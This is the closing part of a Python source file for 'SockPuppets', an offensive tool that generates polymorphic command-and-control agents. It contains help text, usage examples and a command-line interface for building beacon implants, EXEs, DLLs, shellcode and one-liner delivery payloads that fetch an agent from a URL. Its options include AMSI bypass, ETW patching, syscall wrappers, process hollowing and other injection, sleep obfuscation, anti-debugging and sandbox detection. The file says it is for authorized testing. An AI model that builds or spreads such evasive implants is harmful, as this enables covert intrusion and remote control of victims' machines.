    # Generate x86 DLL
    python agent.py --host 192.168.1.100 --port 443 --os windows --dll --arch x86

    # Both architectures
    python agent.py --host 192.168.1.100 --port 443 --os windows --dll --arch x86 x64

    # Execute DLL:
    rundll32.exe <dll_name>,<export_function>

SHELLCODE GENERATION:

    # Raw binary shellcode
    python agent.py --host 192.168.1.100 --port 443 --os windows --shellcode

    # C array format (for C/C++ projects)
    python agent.py --host 192.168.1.100 --port 443 --os windows --shellcode --format c

    # Python format (for Python injectors)
    python agent.py --host 192.168.1.100 --port 443 --os windows --shellcode --format python

    # PowerShell format (for PS injectors)
    python agent.py --host 192.168.1.100 --port 443 --os windows --shellcode --format powershell

ONE-LINER GENERATION:

    # Generate delivery payloads
    python agent.py --host 192.168.1.100 --port 443 --os windows \\
        --oneliners http://192.168.1.100:8000/agent.exe

COMPLETE WORKFLOWS:

    # Red Team Assessment - Full suite
    python agent.py --host 10.0.0.50 --port 443 --os windows \\
        --beacon --interval 300 --jitter 30 \\
        --compile --dll --shellcode --format c \\
        --arch x86 x64 \\
        --oneliners http://10.0.0.50:8000/agent.exe

    # Stealth Operation - Long beacon
    python agent.py --host 192.168.1.100 --port 443 --os windows \\
        --beacon --interval 3600 --jitter 50 \\
        --compile --no-upx

    # Quick Access - Streaming mode
    python agent.py --host 192.168.1.100 --port 8443 --os linux

    # Multi-platform deployment
    python agent.py --host 192.168.1.100 --port 443 \\
        --multi-os --beacon --interval 600 --jitter 25 \\
        --compile --arch x64

OUTPUT STRUCTURE:

    output/
    ├── agent_<hash>_beacon<interval>s_<os>.py    # Python source
    ├── <random>_x64.exe                           # Executable
    ├── <random>_x64.dll                           # DLL
    ├── shellcode_<random>_x64.bin                 # Raw shellcode
    ├── shellcode_<random>_x64.c                   # C array
    ├── shellcode_<random>_x64.py                  # Python array
    ├── shellcode_<random>_x64.ps1                 # PowerShell array
    ├── oneliners.txt                              # One-liner payloads
    └── agent_*.ps1/js/hta                         # Other formats

TIPS:
    • Always use unique agents per target (automatic)
    • Use beacon mode with jitter for stealth
    • Multi-architecture compilation for compatibility
    • One-liners provide multiple delivery options
    • Combine --compile --dll --shellcode for full arsenal
"""
    print(help_text)

def show_main_help():
    """Show main help menu"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
              SockPuppets - Polymorphic Agent Generator v2.0
                        EDR Evasion & Multi-Platform C2
═══════════════════════════════════════════════════════════════════════════

USAGE:
    python agent.py --host <IP> --port <PORT> [OPTIONS]
    python agent.py help [topic]

HELP TOPICS:
    help generate     → Agent generation options and modes
    help agents       → Agent types, features, and OS-specific details
    help formats      → Output formats (EXE, DLL, shellcode)
    help evasion      → EDR evasion techniques and features
    help oneliners    → One-liner payload generation
    help examples     → Comprehensive usage examples

QUICK START:
    # Generate Windows beacon agent
    python agent.py --host 192.168.1.100 --port 443 --os windows --beacon --interval 60

    # Generate for all OS types
    python agent.py --host 192.168.1.100 --port 443 --multi-os

    # Compile to executable with DLL
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --dll

KEY FEATURES:
    ✓ Polymorphic code generation      → Unique signature per agent
    ✓ Advanced EDR evasion             → Anti-debug, sandbox detection
    ✓ Multi-OS support                 → Windows, Linux, macOS
    ✓ Multiple output formats          → EXE, DLL, shellcode
    ✓ 15+ delivery mechanisms          → One-liner generation
    ✓ Entropy reduction (EK47)         → Shannon entropy < 7.0
    ✓ OPSEC-safe                       → No comments, clean code
    ✓ Unique encryption per agent      → Auto-generated keys

COMMON OPTIONS:
    --host <IP>          C2 server address (required)
    --port <PORT>        C2 server port (required)
    --os <TYPE>          Target OS: windows, linux, macos, auto
    --beacon             Enable beacon mode
    --interval <SEC>     Beacon callback interval (default: 60)
    --jitter <PCT>       Beacon timing jitter 0-100% (default: 0)
    --compile            Compile to executable
    --dll                Compile to DLL (Windows)
    --shellcode          Generate shellcode
    --oneliners <URL>    Generate one-liner payloads

For detailed help on any topic:
    python agent.py help <topic>

For authorized security testing only.
"""
    print(help_text)

if __name__ == '__main__':
    import argparse
    import sys

    # Check if help command was requested
    if len(sys.argv) > 1 and sys.argv[1] == 'help':
        if len(sys.argv) > 2:
            topic = sys.argv[2].lower()
            if topic == 'generate':
                show_help_generate()
            elif topic == 'agents':
                show_help_agents()
            elif topic == 'formats':
                show_help_formats()
            elif topic == 'evasion':
                show_help_evasion()
            elif topic == 'oneliners':
                show_help_oneliners()
            elif topic == 'examples':
                show_help_examples()
            else:
                print(f"Unknown help topic: {topic}")
                print("Available topics: generate, agents, formats, evasion, oneliners, examples")
        else:
            show_main_help()
        sys.exit(0)

    parser = argparse.ArgumentParser(
        description='SockPuppets - Polymorphic Agent Generator with EDR Evasion',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='For detailed help: python agent.py help [generate|agents|formats|evasion|oneliners|examples]'
    )
    parser.add_argument('--host', required=True, help='Server host/IP')
    parser.add_argument('--port', type=int, required=True, help='Server port')
    parser.add_argument('--key', default='SOCKPUPPETS_KEY_2026', help='Encryption key (auto-generated by default)')
    parser.add_argument('--beacon', action='store_true', help='Enable beacon mode')
    parser.add_argument('--interval', type=int, default=60, help='Beacon interval in seconds (default: 60)')
    parser.add_argument('--jitter', type=int, default=0, help='Beacon jitter percentage 0-100 (default: 0)')
    parser.add_argument('--compile', action='store_true', help='Compile Python agent to executable')
    parser.add_argument('--dll', action='store_true', help='Compile Python agent to DLL (Windows only)')
    parser.add_argument('--shellcode', action='store_true', help='Generate shellcode from agent')
    parser.add_argument('--format', choices=['raw', 'c', 'python', 'powershell'], default='raw',
                       help='Shellcode output format (default: raw)')
    parser.add_argument('--arch', nargs='+', choices=['x86', 'x64', 'arm64'], default=['x64'],
                       help='Target architecture(s) for compilation (default: x64)')
    parser.add_argument('--no-upx', action='store_true', help='Disable UPX compression')
    parser.add_argument('--icon', type=str, help='Path to icon file (.ico) for executable')
    parser.add_argument('--output', default='output', help='Output directory (default: output)')
    parser.add_argument('--os', dest='target_os', choices=['auto', 'windows', 'linux', 'macos'], default='auto',
                       help='Target operating system (default: auto = current platform)')
    parser.add_argument('--multi-os', dest='multi_os', action='store_true',
                       help='Generate agents for all operating systems (Windows, Linux, macOS)')
    parser.add_argument('--bin', action='store_true',
                       help='Generate raw .bin payloads for packer consumption')
    parser.add_argument('--raw-shellcode', dest='raw_shellcode', action='store_true',
                       help='Generate self-decoding shellcode blobs')
    parser.add_argument('--oneliners', type=str, metavar='URL',
                       help='Generate one-liner payloads for delivery (provide payload URL)')
    parser.add_argument('--transport', choices=['websocket', 'http', 'https'], default='websocket',
                       help='Transport protocol (default: websocket)')

    # Evasion options
    evasion_group = parser.add_argument_group('Evasion options')
    evasion_group.add_argument('--amsi', action='store_true', help='Enable AMSI bypass (Windows, Python/PS)')
    evasion_group.add_argument('--etw', action='store_true', help='Enable ETW patching (Windows, Python/PS)')
    evasion_group.add_argument('--syscalls', choices=['direct', 'indirect'], default=None,
                               help='Enable syscall wrappers: indirect (default), direct')
    evasion_group.add_argument('--inject', choices=['createthread', 'apc', 'hollowing', 'stomp'], default=None,
                               help='Process injection technique')
    evasion_group.add_argument('--inject-target', dest='inject_target', type=str, default=None,
                               help='Target process for injection (default: auto-select)')
    evasion_group.add_argument('--sleep-obf', dest='sleep_obf', choices=['ekko', 'foliage'], default=None,
                               help='Sleep obfuscation technique')
    evasion_group.add_argument('--idle-encrypt', dest='idle_encrypt', type=int, default=30,
                               help='Streaming mode idle encryption threshold in seconds (default: 30)')
    evasion_group.add_argument('--profile', type=str, default='default',
                               help='Malleable C2 profile name (default: default)')
    evasion_group.add_argument('--evasion-all', dest='evasion_all', action='store_true',
                               help='Enable all evasion features with defaults')

    args = parser.parse_args()

    # Handle --evasion-all shortcut
    if args.evasion_all:
        args.amsi = True
        args.etw = True
        if args.syscalls is None:
            args.syscalls = 'indirect'
        if args.inject is None:
            args.inject = 'hollowing'
        if args.sleep_obf is None:
            args.sleep_obf = 'ekko'

    print("[*] Polymorphic Agent Generator with EDR Evasion")
    print("[*] Each generated agent has unique code signatures")
    print()

    generator = AgentGenerator(args.output)
    results = generator.generate_all(
        c2_host=args.host, c2_port=args.port, encryption_key=args.key,
        beacon_mode=args.beacon, beacon_interval=args.interval, beacon_jitter=args.jitter,
        compile_exe=args.compile, compile_dll=args.dll, generate_shellcode=args.shellcode,
        shellcode_format=args.format, architectures=args.arch, upx=not args.no_upx,
        icon=args.icon, target_os=args.target_os, generate_multi_os=args.multi_os,
        generate_bin=args.bin, raw_shellcode=args.raw_shellcode,
        amsi=args.amsi, etw=args.etw, syscalls=args.syscalls,
        inject=args.inject, inject_target=args.inject_target,
        sleep_obf=args.sleep_obf, idle_encrypt=args.idle_encrypt, profile=args.profile,
        transport=args.transport
    )

    print("\n" + "="*60)
    print("[+] Agent generation complete!")
    print("="*60)
    print(f"[+] Output directory: {args.output}")
    if args.beacon:
        jitter_info = f" with {args.jitter}% jitter" if args.jitter > 0 else ""
        print(f"[+] Beacon mode enabled with {args.interval}s interval{jitter_info}")
    if args.multi_os:
        print(f"[+] Generated agents for: Windows, Linux, macOS")
    elif args.target_os != 'auto':
        print(f"[+] Generated agents for: {args.target_os}")
    if args.compile:
        print(f"[+] Compiled for architectures: {', '.join(args.arch)}")
    print("\n[*] Features enabled:")
    print("    - Polymorphic code generation (unique per agent)")
    print("    - Anti-debugging checks")
    print("    - Sandbox detection")
    print("    - String obfuscation")
    print("    - Unique encryption keys")
    print("    - OS-specific optimizations")

    # Generate one-liners if requested
    if hasattr(args, 'oneliners') and args.oneliners:
        print("\n[*] Generating one-liner payloads...")
        oneliners = generator.generate_oneliners(args.oneliners, 'oneliners.txt')
        print(f"[+] Generated {len(oneliners)} one-liner variants")
        print("\n[*] One-liner delivery mechanisms:")
        for name in oneliners.keys():
            print(f"    - {name}")
